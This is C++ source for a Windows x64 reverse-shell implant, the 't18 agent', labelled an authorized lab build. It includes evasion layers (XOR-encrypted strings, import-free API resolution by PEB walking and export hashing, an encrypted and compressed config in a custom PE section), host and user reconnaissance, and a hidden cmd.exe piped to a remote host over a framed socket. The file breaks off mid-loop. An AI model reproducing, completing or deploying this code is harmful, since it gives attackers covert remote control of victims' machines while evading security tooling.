// t18 agent — Windows x64 reverse shell, authorized isolated-lab build.
//
// Evasion layers implemented here:
//   1. Per-string XOR encryption. Every sensitive literal (API names, DLL
//      names, shell command line, marker filenames) exists on disk only as
//      ciphertext in .rdata; it is decrypted into a RAM pool at startup.
//   2. Dynamic API resolution. The PE has no import table and no CRT. The
//      agent walks the PEB module list, finds ntdll by FNV-1a name hash,
//      resolves LdrLoadDll/LdrGetProcedureAddress by export hash, then loads
//      kernel32/ws2_32 and resolves every other API at runtime.
//   3. Custom section + compression. The config (host/port/timings plus a
//      1 KiB build-note field) is LZSS-compressed, XOR-encrypted, and stored
//      in a non-standard PE section named ".t18cfg". At runtime the agent
//      parses its own PE headers to locate the section, decrypts it, and
//      decompresses it in RAM. No config strings appear in the file.
//
// Behaviour matches the t01 agent: framed reverse shell, 30 s heartbeat,
// jittered reconnect, file kill switch. No persistence, no self-copy.
//
// Assumed to run only inside a disposable lab VM / CTF range.

#include <stdint.h>
#include <stddef.h>

#include "gen_blob.h"
#include "gen_strings.h"

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;
typedef int32_t  i32;

#define NTAPI __attribute__((stdcall))
#define INVALID_HANDLE ((void *)(intptr_t)-1)
#define INVALID_SOCKET ((uintptr_t)-1)
#define STILL_ACTIVE 259u

// ------------------------------------------------------------------------
// Freestanding memory primitives (no CRT is linked).
// ------------------------------------------------------------------------
extern "C" void *memcpy(void *d, const void *s, size_t n)
{
    u8 *dp = (u8 *)d;
    const u8 *sp = (const u8 *)s;
    for (size_t i = 0; i < n; i++) dp[i] = sp[i];
    return d;
}

extern "C" void *memmove(void *d, const void *s, size_t n)
{
    u8 *dp = (u8 *)d;
    const u8 *sp = (const u8 *)s;
    if (dp < sp) {
        for (size_t i = 0; i < n; i++) dp[i] = sp[i];
    } else {
        for (size_t i = n; i > 0; i--) dp[i - 1] = sp[i - 1];
    }
    return d;
}

extern "C" void *memset(void *d, int c, size_t n)
{
    u8 *dp = (u8 *)d;
    for (size_t i = 0; i < n; i++) dp[i] = (u8)c;
    return d;
}

extern "C" size_t strlen(const char *s)
{
    size_t n = 0;
    while (s[n]) n++;
    return n;
}

static int streq(const char *a, const char *b)
{
    while (*a && *a == *b) { a++; b++; }
    return *a == *b;
}

static u32 parse_u32(const char *s, int *ok)
{
    u32 v = 0;
    int any = 0;
    while (*s >= '0' && *s <= '9') {
        v = v * 10u + (u32)(*s - '0');
        s++;
        any = 1;
    }
    if (ok) *ok = any && *s == 0;
    return v;
}

// ------------------------------------------------------------------------
// PE / PEB definitions (x64)
// ------------------------------------------------------------------------
struct LIST_ENTRY { void *Flink, *Blink; };
struct UNICODE_STRING { u16 Length, MaximumLength; void *Buffer; };
struct ANSI_STRING { u16 Length, MaximumLength; char *Buffer; };

struct PEB_LDR_DATA {
    u32 Length; u8 Initialized; u8 pad0[3]; void *SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
};

struct PEB {
    u8 InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, Spare;
    u8 pad0[4];
    void *Mutant;
    void *ImageBaseAddress;
    PEB_LDR_DATA *Ldr;
};

struct LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    void *DllBase;
    void *EntryPoint;
    u32 SizeOfImage;
    u8 pad0[4];
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
};

struct EXPORT_DIR {
    u32 Characteristics, TimeDateStamp;
    u16 MajorVersion, MinorVersion;
    u32 Name, Base, NumberOfFunctions, NumberOfNames;
    u32 AddressOfFunctions, AddressOfNames, AddressOfNameOrdinals;
};

static inline void *get_peb(void)
{
    void *p;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(p));
    return p;
}

static u32 fnv1a(const u8 *p, u32 n)
{
    u32 h = 2166136261u;
    for (u32 i = 0; i < n; i++) {
        h ^= p[i];
        h *= 16777619u;
    }
    return h;
}

static u32 fnv1a_cstr(const char *s)
{
    return fnv1a((const u8 *)s, (u32)strlen(s));
}

static u32 fnv1a_wstr(const wchar_t *s)
{
    u32 h = 2166136261u;
    while (*s) {
        wchar_t c = *s++;
        if (c >= L'A' && c <= L'Z') c += 32;
        h ^= (u8)(c & 0xFF);
        h *= 16777619u;
    }
    return h;
}

static void *find_module(u32 name_hash)
{
    PEB *peb = (PEB *)get_peb();
    if (!peb || !peb->Ldr) return 0;
    LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
    for (LIST_ENTRY *it = (LIST_ENTRY *)head->Flink;
         it && it != head; it = (LIST_ENTRY *)it->Flink) {
        LDR_DATA_TABLE_ENTRY *e = (LDR_DATA_TABLE_ENTRY *)((u8 *)it - 0x10);
        if (e->BaseDllName.Buffer && e->BaseDllName.Length &&
            fnv1a_wstr((const wchar_t *)e->BaseDllName.Buffer) == name_hash)
            return e->DllBase;
    }
    return 0;
}

static void *get_export(void *base, u32 name_hash)
{
    u8 *m = (u8 *)base;
    if (!m || *(u16 *)m != 0x5A4D) return 0;
    u32 lfanew = *(u32 *)(m + 0x3C);
    u8 *nt = m + lfanew;
    if (*(u32 *)nt != 0x00004550u) return 0;
    u16 magic = *(u16 *)(nt + 24);
    u32 dd_off = (magic == 0x20B) ? 0x70 : 0x60;
    u32 exp_rva = *(u32 *)(nt + 24 + dd_off);
    if (!exp_rva) return 0;
    EXPORT_DIR *ed = (EXPORT_DIR *)(m + exp_rva);
    u32 *names = (u32 *)(m + ed->AddressOfNames);
    u16 *ords = (u16 *)(m + ed->AddressOfNameOrdinals);
    u32 *funcs = (u32 *)(m + ed->AddressOfFunctions);
    for (u32 i = 0; i < ed->NumberOfNames; i++) {
        const char *n = (const char *)(m + names[i]);
        if (fnv1a_cstr(n) == name_hash)
            return m + funcs[ords[i]];
    }
    return 0;
}

// ------------------------------------------------------------------------
// API surface (all resolved at runtime)
// ------------------------------------------------------------------------
struct sockaddr_in_t { u16 sin_family; u16 sin_port; u32 sin_addr; char sin_zero[8]; };
struct fd_set_t { u32 fd_count; uintptr_t fd_array[64]; };
struct timeval_t { i32 tv_sec; i32 tv_usec; };
struct STARTUPINFOA_t {
    u32 cb;
    char *lpReserved, *lpDesktop, *lpTitle;
    u32 dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars;
    u32 dwFillAttribute, dwFlags;
    u16 wShowWindow, cbReserved2;
    u8 *lpReserved2;
    void *hStdInput, *hStdOutput, *hStdError;
};
struct PROCESS_INFORMATION_t { void *hProcess, *hThread; u32 dwProcessId, dwThreadId; };
struct SECURITY_ATTRIBUTES_t { u32 nLength; void *lpSecurityDescriptor; int bInheritHandle; };

typedef i32 (NTAPI *tLdrLoadDll)(const wchar_t *, u32 *, UNICODE_STRING *, void **);
typedef i32 (NTAPI *tLdrGetProc)(void *, ANSI_STRING *, u32, void **);

typedef int  (NTAPI *tCreateProcessA)(const char *, char *, void *, void *, int, u32, void *, const char *, STARTUPINFOA_t *, PROCESS_INFORMATION_t *);
typedef int  (NTAPI *tCreatePipe)(void **, void **, SECURITY_ATTRIBUTES_t *, u32);
typedef int  (NTAPI *tReadFile)(void *, void *, u32, u32 *, void *);
typedef int  (NTAPI *tWriteFile)(void *, const void *, u32, u32 *, void *);
typedef int  (NTAPI *tPeekNamedPipe)(void *, void *, u32, u32 *, u32 *, u32 *);
typedef int  (NTAPI *tTerminateProcess)(void *, u32);
typedef int  (NTAPI *tGetExitCodeProcess)(void *, u32 *);
typedef u32  (NTAPI *tGetFileAttributesA)(const char *);
typedef u32  (NTAPI *tGetTempPathA)(u32, char *);
typedef int  (NTAPI *tGetComputerNameA)(char *, u32 *);
typedef int  (NTAPI *tGetUserNameA)(char *, u32 *);
typedef u32  (NTAPI *tGetCurrentProcessId)(void);
typedef void (NTAPI *tSleep)(u32);
typedef u32  (NTAPI *tGetTickCount)(void);
typedef void (NTAPI *tExitProcess)(u32);
typedef char *(NTAPI *tGetCommandLineA)(void);
typedef void *(NTAPI *tCreateFileA)(const char *, u32, u32, void *, u32, u32, void *);
typedef int  (NTAPI *tSetHandleInformation)(void *, u32, u32);
typedef u32  (NTAPI *tWaitForSingleObject)(void *, u32);
typedef int  (NTAPI *tCloseHandle)(void *);

typedef int  (NTAPI *tWSAStartup)(u16, void *);
typedef int  (NTAPI *tWSAGetLastError)(void);
typedef uintptr_t (NTAPI *tSocket)(int, int, int);
typedef int  (NTAPI *tConnect)(uintptr_t, const void *, int);
typedef int  (NTAPI *tSend)(uintptr_t, const char *, int, int);
typedef int  (NTAPI *tRecv)(uintptr_t, char *, int, int);
typedef int  (NTAPI *tClosesocket)(uintptr_t);
typedef int  (NTAPI *tSelect)(int, fd_set_t *, fd_set_t *, fd_set_t *, timeval_t *);
typedef u32  (NTAPI *tInetAddr)(const char *);
typedef int  (NTAPI *tIoctlsocket)(uintptr_t, long, u32 *);

struct Api {
    tLdrLoadDll LdrLoadDll;
    tLdrGetProc LdrGetProcedureAddress;

    tCreateProcessA CreateProcessA;
    tCreatePipe CreatePipe;
    tReadFile ReadFile;
    tWriteFile WriteFile;
    tPeekNamedPipe PeekNamedPipe;
    tTerminateProcess TerminateProcess;
    tGetExitCodeProcess GetExitCodeProcess;
    tGetFileAttributesA GetFileAttributesA;
    tGetTempPathA GetTempPathA;
    tGetComputerNameA GetComputerNameA;
    tGetUserNameA GetUserNameA;
    tGetCurrentProcessId GetCurrentProcessId;
    tSleep Sleep;
    tGetTickCount GetTickCount;
    tExitProcess ExitProcess;
    tGetCommandLineA GetCommandLineA;
    tCreateFileA CreateFileA;
    tSetHandleInformation SetHandleInformation;
    tWaitForSingleObject WaitForSingleObject;
    tCloseHandle CloseHandle;

    tWSAStartup WSAStartup;
    tWSAGetLastError WSAGetLastError;
    tSocket socket;
    tConnect connect;
    tSend send;
    tRecv recv;
    tClosesocket closesocket;
    tSelect select;
    tInetAddr inet_addr;
    tIoctlsocket ioctlsocket;
};

static Api g_api;
static char g_strpool[T18S_COUNT][T18_STR_MAX];

static void decrypt_strings(void)
{
    for (int i = 0; i < T18S_COUNT; i++) {
        const T18StrDef *d = &T18_STRS[i];
        u8 k = d->key;
        for (u8 j = 0; j < d->len; j++)
            g_strpool[i][j] = (char)(d->data[j] ^ k);
        g_strpool[i][d->len] = 0;
    }
}

static const char *S(int id) { return g_strpool[id]; }

static void *load_dll(const char *name)
{
    wchar_t w[96];
    u16 n = 0;
    while (name[n] && n < 95) { w[n] = (wchar_t)(u8)name[n]; n++; }
    w[n] = 0;
    UNICODE_STRING us;
    us.Buffer = w;
    us.Length = (u16)(n * 2);
    us.MaximumLength = (u16)((n + 1) * 2);
    void *mod = 0;
    if (g_api.LdrLoadDll(0, 0, &us, &mod) != 0) return 0;
    return mod;
}

static void *get_proc(void *mod, const char *name)
{
    u16 n = 0;
    while (name[n]) n++;
    ANSI_STRING as;
    as.Buffer = (char *)name;
    as.Length = n;
    as.MaximumLength = (u16)(n + 1);
    void *p = 0;
    if (g_api.LdrGetProcedureAddress(mod, &as, 0, &p) != 0) return 0;
    return p;
}

#define RESOLVE(field, type, mod, sid)                          \
    do {                                                        \
        g_api.field = (type)get_proc((mod), S(sid));            \
        if (!g_api.field) return 0;                             \
    } while (0)

static int resolve_apis(void)
{
    void *ntdll = find_module(H_MOD_NTDLL);
    if (!ntdll) return 0;

    g_api.LdrLoadDll = (tLdrLoadDll)get_export(ntdll, H_LDR_LOADDLL);
    g_api.LdrGetProcedureAddress = (tLdrGetProc)get_export(ntdll, H_LDR_GETPROC);
    if (!g_api.LdrLoadDll || !g_api.LdrGetProcedureAddress) return 0;

    void *k32 = load_dll(S(T18S_KERNEL32));
    void *ws2 = load_dll(S(T18S_WS2_32));
    void *adv = load_dll(S(T18S_ADVAPI32));
    if (!k32 || !ws2 || !adv) return 0;

    RESOLVE(ExitProcess, tExitProcess, k32, T18S_ExitProcess);
    RESOLVE(CreateProcessA, tCreateProcessA, k32, T18S_CreateProcessA);
    RESOLVE(CreatePipe, tCreatePipe, k32, T18S_CreatePipe);
    RESOLVE(ReadFile, tReadFile, k32, T18S_ReadFile);
    RESOLVE(WriteFile, tWriteFile, k32, T18S_WriteFile);
    RESOLVE(PeekNamedPipe, tPeekNamedPipe, k32, T18S_PeekNamedPipe);
    RESOLVE(TerminateProcess, tTerminateProcess, k32, T18S_TerminateProcess);
    RESOLVE(GetExitCodeProcess, tGetExitCodeProcess, k32, T18S_GetExitCodeProcess);
    RESOLVE(GetFileAttributesA, tGetFileAttributesA, k32, T18S_GetFileAttributesA);
    RESOLVE(GetTempPathA, tGetTempPathA, k32, T18S_GetTempPathA);
    RESOLVE(GetComputerNameA, tGetComputerNameA, k32, T18S_GetComputerNameA);
    RESOLVE(GetUserNameA, tGetUserNameA, adv, T18S_GetUserNameA);
    RESOLVE(GetCurrentProcessId, tGetCurrentProcessId, k32, T18S_GetCurrentProcessId);
    RESOLVE(Sleep, tSleep, k32, T18S_Sleep);
    RESOLVE(GetTickCount, tGetTickCount, k32, T18S_GetTickCount);
    RESOLVE(GetCommandLineA, tGetCommandLineA, k32, T18S_GetCommandLineA);
    RESOLVE(CreateFileA, tCreateFileA, k32, T18S_CreateFileA);
    RESOLVE(SetHandleInformation, tSetHandleInformation, k32, T18S_SetHandleInformation);
    RESOLVE(WaitForSingleObject, tWaitForSingleObject, k32, T18S_WaitForSingleObject);
    RESOLVE(CloseHandle, tCloseHandle, k32, T18S_CloseHandle);

    RESOLVE(WSAStartup, tWSAStartup, ws2, T18S_WSAStartup);
    RESOLVE(WSAGetLastError, tWSAGetLastError, ws2, T18S_WSAGetLastError);
    RESOLVE(socket, tSocket, ws2, T18S_socket);
    RESOLVE(connect, tConnect, ws2, T18S_connect);
    RESOLVE(send, tSend, ws2, T18S_send);
    RESOLVE(recv, tRecv, ws2, T18S_recv);
    RESOLVE(closesocket, tClosesocket, ws2, T18S_closesocket);
    RESOLVE(select, tSelect, ws2, T18S_select);
    RESOLVE(inet_addr, tInetAddr, ws2, T18S_inet_addr);
    RESOLVE(ioctlsocket, tIoctlsocket, ws2, T18S_ioctlsocket);
    return 1;
}

// ------------------------------------------------------------------------
// Config: locate .t18cfg by PE self-parse, decrypt, decompress.
// ------------------------------------------------------------------------
static u32 rd16(const u8 *p) { return (u32)p[0] | ((u32)p[1] << 8); }
static u32 rd32(const u8 *p)
{
    return (u32)p[0] | ((u32)p[1] << 8) | ((u32)p[2] << 16) | ((u32)p[3] << 24);
}

static u8 blob_key_byte(u32 i)
{
    return (u8)((T18_BLOB_KEY >> (8 * (i & 3))) & 0xFF);
}

static const u8 *find_cfg_section(u32 *out_size)
{
    PEB *peb = (PEB *)get_peb();
    u8 *img = peb ? (u8 *)peb->ImageBaseAddress : 0;
    if (!img || *(u16 *)img != 0x5A4D) return 0;
    u32 lfanew = *(u32 *)(img + 0x3C);
    u8 *nt = img + lfanew;
    if (*(u32 *)nt != 0x00004550u) return 0;
    u16 nsec = *(u16 *)(nt + 6);
    u16 optsz = *(u16 *)(nt + 20);
    u8 *sec = nt + 24 + optsz;
    for (u16 i = 0; i < nsec; i++) {
        u8 *sh = sec + (u32)i * 40;
        if (fnv1a(sh, 8) == T18_SECTION_HASH) {
            u32 va = rd32(sh + 12);
            u32 raw = rd32(sh + 16);
            if (out_size) *out_size = raw;
            return img + va;
        }
    }
    return 0;
}

static int lzss_decompress(const u8 *src, u32 src_len, u8 *dst, u32 dst_cap, u32 out_len)
{
    u32 sp = 0, dp = 0;
    if (out_len > dst_cap) return 0;
    while (dp < out_len) {
        if (sp >= src_len) return 0;
        u8 flags = src[sp++];
        for (int bit = 0; bit < 8 && dp < out_len; bit++) {
            if (flags & 1) {
                if (sp >= src_len) return 0;
                dst[dp++] = src[sp++];
            } else {
                if (sp + 1 >= src_len) return 0;
                u32 b0 = src[sp++];
                u32 b1 = src[sp++];
                u32 off = b0 | ((b1 & 0x0F) << 8);
                u32 len = (b1 >> 4) + 3;
                if (off == 0 || off > dp) return 0;
                for (u32 k = 0; k < len && dp < out_len; k++)
                    dst[dp] = dst[dp - off], dp++;
            }
            flags >>= 1;
        }
    }
    return 1;
}

static u8 g_cfg[2048];
static char g_host[64];
static u16 g_port;
static u32 g_hb_ms, g_reconnect_ms, g_jitter_ms;

static int load_config(void)
{
    u32 sec_size = 0;
    const u8 *sec = find_cfg_section(&sec_size);
    const u8 *src;
    u32 avail;
    if (sec && sec_size) {
        src = sec;
        avail = sec_size;
    } else {
        src = T18_BLOB;                 // fallback: direct symbol
        avail = (u32)sizeof(T18_BLOB);
    }
    if (avail > 1024) avail = 1024;

    u8 tmp[1024];
    for (u32 i = 0; i < avail; i++) tmp[i] = src[i] ^ blob_key_byte(i);

    u32 raw_len = rd32(tmp);
    if (raw_len < 32 || raw_len > sizeof(g_cfg)) return 0;
    if (!lzss_decompress(tmp + 4, avail - 4, g_cfg, sizeof(g_cfg), raw_len)) return 0;

    if (rd32(g_cfg) != 0x54313843u) return 0;      // "T18C"
    if (rd16(g_cfg + 4) != 1) return 0;
    u32 port = rd16(g_cfg + 6);
    u32 hb = rd32(g_cfg + 8);
    u32 rec = rd32(g_cfg + 12);
    u32 jit = rd32(g_cfg + 16);
    u32 hlen = rd16(g_cfg + 20);
    if (port == 0 || port > 65535 || hlen == 0 || hlen >= sizeof(g_host)) return 0;
    if (22 + hlen > raw_len) return 0;
    if (hb < 1000 || hb > 3600000) return 0;
    if (rec < 100 || rec > 600000 || jit > rec) return 0;

    g_port = (u16)port;
    g_hb_ms = hb;
    g_reconnect_ms = rec;
    g_jitter_ms = jit;
    for (u32 i = 0; i < hlen; i++) g_host[i] = (char)g_cfg[22 + i];
    g_host[hlen] = 0;
    return 1;
}

// ------------------------------------------------------------------------
// CLI overrides (-t/-p/-i/-v), test convenience only.
// ------------------------------------------------------------------------
static int g_verbose;

static int next_token(const char **pp, char *out, u32 cap)
{
    const char *p = *pp;
    while (*p == ' ' || *p == '\t') p++;
    if (!*p) return 0;
    u32 n = 0;
    if (*p == '"') {
        p++;
        while (*p && *p != '"') {
            if (n + 1 < cap) out[n++] = *p;
            p++;
        }
        if (*p == '"') p++;
    } else {
        while (*p && *p != ' ' && *p != '\t') {
            if (n + 1 < cap) out[n++] = *p;
            p++;
        }
    }
    out[n] = 0;
    *pp = p;
    return 1;
}

static void parse_cli(void)
{
    const char *p = g_api.GetCommandLineA();
    if (!p) return;
    char arg[128];
    if (!next_token(&p, arg, sizeof arg)) return;   // argv[0]
    while (next_token(&p, arg, sizeof arg)) {
        if (streq(arg, "-v")) {
            g_verbose = 1;
        } else if (streq(arg, "-t")) {
            if (next_token(&p, arg, sizeof arg) && arg[0]) {
                u32 i = 0;
                while (arg[i] && i + 1 < sizeof(g_host)) { g_host[i] = arg[i]; i++; }
                g_host[i] = 0;
            }
        } else if (streq(arg, "-p")) {
            if (next_token(&p, arg, sizeof arg)) {
                int ok = 0;
                u32 v = parse_u32(arg, &ok);
                if (ok && v > 0 && v <= 65535) g_port = (u16)v;
            }
        } else if (streq(arg, "-i")) {
            if (next_token(&p, arg, sizeof arg)) {
                int ok = 0;
                u32 v = parse_u32(arg, &ok);
                if (ok && v >= 1 && v <= 3600) g_hb_ms = v * 1000u;
            }
        }
    }
}

// ------------------------------------------------------------------------
// Paths, logging, kill switch
// ------------------------------------------------------------------------
static char g_tmpdir[260];
static char g_killpath[300];
static char g_logpath[300];
static void *g_log = INVALID_HANDLE;

static void build_paths(void)
{
    u32 n = g_api.GetTempPathA(sizeof(g_tmpdir), g_tmpdir);
    if (n == 0 || n >= sizeof(g_tmpdir)) {
        const char *fb = "C:\\Windows\\Temp\\";
        u32 i = 0;
        while (fb[i]) { g_tmpdir[i] = fb[i]; i++; }
        g_tmpdir[i] = 0;
    }
    u32 len = (u32)strlen(g_tmpdir);
    if (len == 0 || g_tmpdir[len - 1] != '\\') {
        g_tmpdir[len++] = '\\';
        g_tmpdir[len] = 0;
    }
    const char *kill = S(T18S_KILL_FILE);
    const char *log = S(T18S_LOG_FILE);
    u32 i = 0;
    while (g_tmpdir[i] && i + 1 < sizeof(g_killpath)) { g_killpath[i] = g_tmpdir[i]; i++; }
    u32 base = i;
    for (u32 j = 0; kill[j] && base + j + 1 < sizeof(g_killpath); j++) g_killpath[base + j] = kill[j];
    g_killpath[base + strlen(kill)] = 0;

    i = 0;
    while (g_tmpdir[i] && i + 1 < sizeof(g_logpath)) { g_logpath[i] = g_tmpdir[i]; i++; }
    base = i;
    for (u32 j = 0; log[j] && base + j + 1 < sizeof(g_logpath); j++) g_logpath[base + j] = log[j];
    g_logpath[base + strlen(log)] = 0;
}

static void log_open(void)
{
    if (!g_verbose) return;
    g_log = g_api.CreateFileA(g_logpath, 4 /*FILE_APPEND_DATA*/, 3 /*share rw*/,
                              0, 4 /*OPEN_ALWAYS*/, 0x80 /*NORMAL*/, 0);
}

static void log_line(const char *a, const char *b)
{
    if (g_log == INVALID_HANDLE || g_log == 0) return;
    char buf[256];
    u32 n = 0;
    const char *pre = "t18: ";
    while (*pre && n + 1 < sizeof buf) buf[n++] = *pre++;
    while (*a && n + 1 < sizeof buf) buf[n++] = *a++;
    if (b) {
        if (n + 1 < sizeof buf) buf[n++] = ' ';
        while (*b && n + 1 < sizeof buf) buf[n++] = *b++;
    }
    if (n + 1 < sizeof buf) buf[n++] = '\n';
    u32 wrote = 0;
    g_api.WriteFile(g_log, buf, n, &wrote, 0);
}

static int kill_file_present(void)
{
    return g_api.GetFileAttributesA(g_killpath) != 0xFFFFFFFFu;
}

// Returns 0 if the kill switch fired during the sleep.
static int sleep_kill_aware(u32 ms)
{
    u32 done = 0;
    while (done < ms) {
        if (kill_file_present()) return 0;
        u32 slice = (ms - done) > 100 ? 100 : (ms - done);
        g_api.Sleep(slice);
        done += slice;
    }
    return 1;
}

static u32 reconnect_delay(void)
{
    u32 span = g_jitter_ms * 2u + 1u;
    return g_reconnect_ms - g_jitter_ms + (g_api.GetTickCount() % span);
}

// ------------------------------------------------------------------------
// Networking
// ------------------------------------------------------------------------
static int g_wsa_done;

static uintptr_t net_connect(void)
{
    if (!g_wsa_done) {
        u8 wsa[512];
        memset(wsa, 0, sizeof wsa);
        if (g_api.WSAStartup(0x0202, wsa) != 0) return INVALID_SOCKET;
        g_wsa_done = 1;
    }
    u32 addr = g_api.inet_addr(g_host);
    if (addr == 0xFFFFFFFFu) return INVALID_SOCKET;

    uintptr_t s = g_api.socket(2, 1, 6);
    if (s == INVALID_SOCKET) return INVALID_SOCKET;
    g_api.SetHandleInformation((void *)s, 1 /*HANDLE_FLAG_INHERIT*/, 0);

    u32 nb = 1;
    g_api.ioctlsocket(s, 0x8004667EL /*FIONBIO*/, &nb);

    sockaddr_in_t sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = 2;
    sa.sin_port = (u16)((g_port >> 8) | (g_port << 8));
    sa.sin_addr = addr;

    int r = g_api.connect(s, &sa, (int)sizeof sa);
    if (r != 0) {
        if (g_api.WSAGetLastError() != 10035 /*WSAEWOULDBLOCK*/) {
            g_api.closesocket(s);
            return INVALID_SOCKET;
        }
        fd_set_t wr;
        wr.fd_count = 1;
        wr.fd_array[0] = s;
        timeval_t tv;
        tv.tv_sec = 5;
        tv.tv_usec = 0;
        int sel = g_api.select(0, 0, &wr, 0, &tv);
        if (sel <= 0) {
            g_api.closesocket(s);
            return INVALID_SOCKET;
        }
        r = g_api.connect(s, &sa, (int)sizeof sa);
        if (r != 0 && g_api.WSAGetLastError() != 10056 /*WSAEISCONN*/) {
            g_api.closesocket(s);
            return INVALID_SOCKET;
        }
    }
    nb = 0;
    g_api.ioctlsocket(s, 0x8004667EL, &nb);
    return s;
}

static int send_all(uintptr_t s, const u8 *p, u32 n)
{
    while (n) {
        int r = g_api.send(s, (const char *)p, (int)n, 0);
        if (r <= 0) return 0;
        p += (u32)r;
        n -= (u32)r;
    }
    return 1;
}

enum { FT_INFO = 'I', FT_DATA = 'D', FT_HB = 'H', FT_EXIT = 'X', FT_KILL = 'K' };

static int send_frame(uintptr_t s, u8 type, const u8 *data, u32 len)
{
    u8 hdr[5];
    hdr[0] = type;
    hdr[1] = (u8)(len >> 24);
    hdr[2] = (u8)(len >> 16);
    hdr[3] = (u8)(len >> 8);
    hdr[4] = (u8)len;
    if (!send_all(s, hdr, 5)) return 0;
    if (len && !send_all(s, data, len)) return 0;
    return 1;
}

struct Append {
    char b[256];
    u32 n;
};

static void ap_str(Append *a, const char *s)
{
    while (*s && a->n + 1 < sizeof a->b) a->b[a->n++] = *s++;
    a->b[a->n] = 0;
}

static void ap_u32(Append *a, u32 v)
{
    char tmp[12];
    int i = 0;
    if (v == 0) { ap_str(a, "0"); return; }
    while (v && i < 11) { tmp[i++] = (char)('0' + v % 10u); v /= 10u; }
    while (i > 0 && a->n + 1 < sizeof a->b) a->b[a->n++] = tmp[--i];
    a->b[a->n] = 0;
}

static int send_info(uintptr_t s)
{
    char host[64], user[64];
    u32 hn = sizeof host, un = sizeof user;
    if (!g_api.GetComputerNameA(host, &hn)) { host[0] = '?'; host[1] = 0; }
    if (!g_api.GetUserNameA(user, &un)) { user[0] = '?'; user[1] = 0; }

    Append a;
    a.n = 0;
    a.b[0] = 0;
    ap_str(&a, "t18 host=");
    ap_str(&a, host);
    ap_str(&a, " user=");
    ap_str(&a, user);
    ap_str(&a, " pid=");
    ap_u32(&a, g_api.GetCurrentProcessId());
    ap_str(&a, " arch=x64");
    return send_frame(s, FT_INFO, (const u8 *)a.b, a.n);
}

// ------------------------------------------------------------------------
// Session: cmd.exe child + framed socket pump
// ------------------------------------------------------------------------
static void cleanup_child(PROCESS_INFORMATION_t *pi, void *in_w, void *out_r)
{
    u32 code = 0;
    if (pi->hProcess) {
        if (g_api.GetExitCodeProcess(pi->hProcess, &code) && code == STILL_ACTIVE)
            g_api.TerminateProcess(pi->hProcess, 0);
        g_api.WaitForSingleObject(pi->hProcess, 500);
    }
    if (in_w && in_w != INVALID_HANDLE) g_api.CloseHandle(in_w);
    if (out_r && out_r != INVALID_HANDLE) g_api.CloseHandle(out_r);
    if (pi->hThread) g_api.CloseHandle(pi->hThread);
    if (pi->hProcess) g_api.CloseHandle(pi->hProcess);
}

// 0 = session ended (reconnect), 1 = kill switch fired (exit process)
static int run_session(uintptr_t s)
{
    void *in_r = INVALID_HANDLE, *in_w = INVALID_HANDLE;
    void *out_r = INVALID_HANDLE, *out_w = INVALID_HANDLE;
    SECURITY_ATTRIBUTES_t sa;
    memset(&sa, 0, sizeof sa);
    sa.nLength = sizeof sa;
    sa.bInheritHandle = 1;

    if (!g_api.CreatePipe(&in_r, &in_w, &sa, 0)) return 0;
    if (!g_api.CreatePipe(&out_r, &out_w, &sa, 0)) {
        g_api.CloseHandle(in_r); g_api.CloseHandle(in_w);
        return 0;
    }
    g_api.SetHandleInformation(in_w, 1, 0);
    g_api.SetHandleInformation(out_r, 1, 0);

    char cmdline[64];
    const char *cl = S(T18S_CMD_LINE);
    u32 cln = (u32)strlen(cl);
    if (cln >= sizeof cmdline) cln = sizeof cmdline - 1;
    memcpy(cmdline, cl, cln);
    cmdline[cln] = 0;

    STARTUPINFOA_t si;
    memset(&si, 0, sizeof si);
    si.cb = sizeof si;
    si.dwFlags = 0x100;                 // STARTF_USESTDHANDLES
    si.hStdInput = in_r;
    si.hStdOutput = out_w;
    si.hStdError = out_w;

    PROCESS_INFORMATION_t pi;
    memset(&pi, 0, sizeof pi);
    int ok = g_api.CreateProcessA(0, cmdline, 0, 0, 1,
                                  0x08000000 /*CREATE_NO_WINDOW*/,
                                  0, 0, &si, &pi);
    g_api.CloseHandle(in_r);
    g_api.CloseHandle(out_w);
    if (!ok) {
        g_api.CloseHandle(in_w);
        g_api.CloseHandle(out_r);
        log_line("shell spawn failed", 0);
        return 0;
    }

    static u8 frame_buf[70000];
    static u8 out_buf[4096];
    u32 frame_len = 0;
    u32 last_hb = g_api.GetTickCount();
    int over = 0;

    while (!over) {
        if (kill_file_present()) {
            log_line("kill switch (file)", 0);
            cleanup_child(&pi, in_w, out_r);
            return 1;
        }

        fd_set_t rf;
        rf.fd_count = 1;
        rf.fd_array[0] = s;
        timeval_t tv;
        tv.tv_sec = 1;
        tv.tv_usec = 0;
        int sel = g_api.select(0, &rf, 0, 0, &tv);
        if (sel > 0) {
            u8 tmp[8192];
            int r = g_api.recv(s, (char *)tmp, (int)sizeof tmp, 0);
            if (r <= 0) { over = 1; break; }
            if (frame_len + (u32)r > sizeof frame_buf) { over = 1; break; }
            memcpy(frame_buf + frame_len, tmp, (u32)r);
            frame_len += (u32)r;

            u32 off = 0;
            while (frame_len - off >= 5) {
                u32 plen = ((u32)frame_buf[off + 1] << 24) | ((u32)frame_buf[off + 2] << 16) |
                           ((u32)frame_buf[off + 3] << 8) | (u32)frame_buf[off + 4];
                if (plen > 65536) { over = 1; break; }
                if (frame_len - off < 5 + plen) break;
                u8 type = frame_buf[off];
                const u8 *payload = frame_buf + off + 5;
                if (type == FT_DATA && plen) {
                    u32 wrote = 0;
                    if (!g_api.WriteFile(in_w, payload, plen, &wrote, 0) || wrote != plen) {
                        over = 1;
                        break;
                    }
                } else if (type == FT_EXIT) {
                    over = 1;
                    break;
                } else if (type == FT_KILL) {
                    log_line("kill switch (frame)", 0);
                    cleanup_child(&pi, in_w, out_r);
                    return 1;
                }
                off += 5 + plen;
            }
            if (off) {
                memmove(frame_buf, frame_buf + off, frame_len - off);
                frame_len -= off;
            }
            if (over) break;
        }

        for (;;) {
            u32 avail = 0;
